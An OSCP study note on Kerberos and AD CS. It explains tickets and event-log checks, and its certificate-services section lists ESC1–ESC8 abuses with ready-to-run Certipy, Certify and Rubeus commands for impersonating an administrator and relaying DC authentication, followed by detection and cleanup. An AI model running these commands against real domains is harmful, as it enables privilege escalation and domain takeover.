---
title: Kerberos and certificates
description: The domain controller’s Key Distribution Center (KDC) includes the Authentication Service (AS) and Ticket Granting Service (TGS).
tags:
  - oscp
  - academy
  - active-directory
  - kerberos
  - kerberoasting
  - persistence
  - adcs
  - certificates
  - certipy
  - esc
---
 
# Kerberos and certificates
 
> **Tool choice.** Use NetExec for routine LDAP inventory. Use Windows ticket utilities and domain-controller event logs for Kerberos-specific verification.
 
[[OSCP/06-Active-Directory/README|Active Directory]] · [[OSCP/Reference/00-Study-Topics|Study topics]]
 
## Kerberos protocol
 
The domain controller’s Key Distribution Center (KDC) includes the Authentication Service (AS) and Ticket Granting Service (TGS). AS-REQ → AS-REP returns a TGT protected by the krbtgt key. TGS-REQ → TGS-REP uses the TGT to obtain a service ticket protected by the service key. The application can use group memberships in the Privilege Attribute Certificate (PAC) for authorization.
 
## Local ticket checks
 
Run in Command Prompt under the Windows logon session you are documenting.
 
```cmd
REM NXC quick reference: nxc ldap --help
klist                         & REM Cached Kerberos tickets for this logon session
w32tm /query /status /verbose & REM Local clock source and synchronization status
```
 
Read the client and server names together. A server entry such as `krbtgt/EXAMPLE.TEST` identifies a ticket-granting ticket. A server entry such as `cifs/files.example.test` identifies a service ticket. Record the expiry and time zone before comparing the cache with event logs.
 
**Example.** A cached CIFS ticket and a denied file read can coexist. Record the ticket and access denial separately. The cache alone cannot establish which authentication method the file server accepted.
 
## Kerberos event review
 
Use Windows PowerShell with an authorized export of the domain controller’s Security log named `DC-Security.evtx` in the current directory.
 
```powershell
# NXC quick reference: nxc ldap --help
$log = (Resolve-Path -LiteralPath '.\DC-Security.evtx' -ErrorAction Stop).Path  # Absolute path to the saved log
Get-WinEvent -FilterHashtable @{Path=$log; Id=4768,4769,4771} | Group-Object Id | Select-Object Name, Count  # Count records by event ID
```
 
| Event | What the DC recorded               | Interpretation                                    |
|-------|------------------------------------|---------------------------------------------------|
| 4768  | TGT request                        | Check the result code and client identity.        |
| 4769  | Service ticket request             | Check the requested service and result code.      |
| 4771  | Kerberos preauthentication failure | Review the failure code before assigning a cause. |
 
The counts cover only the exported time window. A single 4769 event does not establish Kerberoasting. A 4771 failure does not establish that an account is exempt from preauthentication. Check for missing audit coverage before interpreting absent events.
 
## AS-REP roasting, delegation and ticket reuse
 
AS-REP roasting concerns offline guessing when Kerberos preauthentication is disabled. Review exemptions. Delegation allows services to act for users. Check unconstrained delegation, allowed destinations for constrained delegation and trusted identities for resource-based delegation. Pass-the-ticket reuses existing tickets, making endpoint session protection important.
 
→ Commands: [[OSCP/06-Active-Directory/03-Kerberos-Certificates-and-Delegation|Kerberos, certs & delegation]] (AS-REP roast, S4U/RBCD, ticket handling).
 
## Kerberoasting
 
An SPN identifies a service instance. Requesting its ticket generally requires less privilege than accessing the application. Weak service passwords are vulnerable to offline guessing. Review privileged accounts with long-lived passwords and prefer managed service accounts where supported.
 
→ Commands: [[OSCP/06-Active-Directory/03-Kerberos-Certificates-and-Delegation#Kerberoasting step 4 crackable user service accounts|Kerberoasting CLI]].
 
## Golden ticket
 
A forged TGT involves the domain’s krbtgt key. The client normally still presents the TGT to a KDC for service tickets. Recovery includes removing persistent access and coordinating two krbtgt rotations with replication and ticket lifetime checks between them.
 
→ Full note: [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]].
 
## Silver ticket
 
A forged service ticket involves a service key. Review all services sharing that identity. PAC validation can involve a domain controller. Compare service logons with ticket issuance records, accounting for cached tickets.
 
→ Full note: [[OSCP/06-Active-Directory/09-Silver-Ticket|Silver Ticket]].
 
## Certificate services (AD CS)
 
### Core concept — when it applies
AD CS issues certificates. When a **template** or the **CA** is misconfigured, a low-privileged user can obtain a certificate that **authenticates as someone else** (often a Domain Admin or a DC) via **PKINIT**. Because certificates are **long-lived**, this is both an escalation *and* a persistence technique: a stolen/forged cert keeps working through password resets until it expires or is revoked.
 
### Prerequisites
- **Identity/access:** enrollment rights to a vulnerable template, or control that lets you weaken one (ESC4/ESC7), or the ability to coerce+relay (ESC8).
- **Reachable CA** and certificate-based auth enabled (PKINIT / Schannel).
- **Tooling:** **Certipy** (Linux); **Certify** + **Rubeus** (Windows).
 
### ESC quick reference
| ESC | Misconfiguration | Abuse |
|-----|------------------|-------|
| **ESC1** | Template allows **enrollee-supplied SAN** + client-auth EKU | Request a cert with SAN = `administrator` → authenticate as them |
| **ESC2** | Template has **Any Purpose** / no EKU | Use the cert for any purpose, incl. client auth |
| **ESC3** | **Enrollment Agent** template | Enroll *on behalf of* another user |
| **ESC4** | **Weak ACL on the template** (you can edit it) | Rewrite it into an ESC1, then abuse |
| **ESC6** | CA flag **EDITF_ATTRIBUTESUBJECTALTNAME2** | Supply a SAN on *any* template |
| **ESC7** | You hold **ManageCA / ManageCertificates** | Enable a template or approve a pending request |
| **ESC8** | **HTTP web enrollment** + NTLM | **Relay** a coerced DC's auth to the CA → get a DC cert |
 
### Commands (Certipy)
```bash
# Find vulnerable templates/CA
certipy find -u user@domain -p PASS -dc-ip DC -vulnerable -stdout
 
# ESC1 — request as a privileged user via SAN, then authenticate
certipy req -u user@domain -p PASS -dc-ip DC -ca CA-NAME -template VulnTemplate -upn administrator@domain
certipy auth -pfx administrator.pfx -dc-ip DC          # → TGT + NT hash
 
# ESC8 — relay coerced auth to CA web enrollment (pair with PetitPotam)
certipy relay -target http://CA-HOST/certsrv/certfnsh.asp -template DomainController
```
```powershell
# Windows equivalents
Certify.exe find /vulnerable
Certify.exe request /ca:CA-HOST\CA-NAME /template:VulnTemplate /altname:administrator
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /getcredentials /nowrap
```
Coercion for ESC8 lives in [[OSCP/06-Active-Directory/04-Name-Resolution-Poisoning#Coerce authentication dont-wait-for-a-mistake|name-resolution poisoning]].
 
### Detection & cleanup
- **CA logs:** events **4886** (cert requested) and **4887** (cert issued) — compare requester vs. the SAN/UPN in the issued cert. A mismatch (user X requests a cert for `administrator`) is the ESC1 tell.
- **4768** with pre-auth type **PKINIT** shows certificate-based TGT requests.
- **Cleanup:** revert any ACL/template change you made (ESC4/ESC7); **revoke** issued certificates. Note that a reset password does **not** invalidate an already-issued cert — revocation or expiry does.
 
### Worked example
- [[Writeups/HTB-Machines/Logging-Writeup|Logging]]: Shadow Credentials → NT hash → ADCS supplied a trusted WSUS certificate.
 
## Related
 
- [[OSCP/06-Active-Directory/03-Kerberos-Certificates-and-Delegation]]
- [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]]
- [[OSCP/06-Active-Directory/09-Silver-Ticket|Silver Ticket]]
 
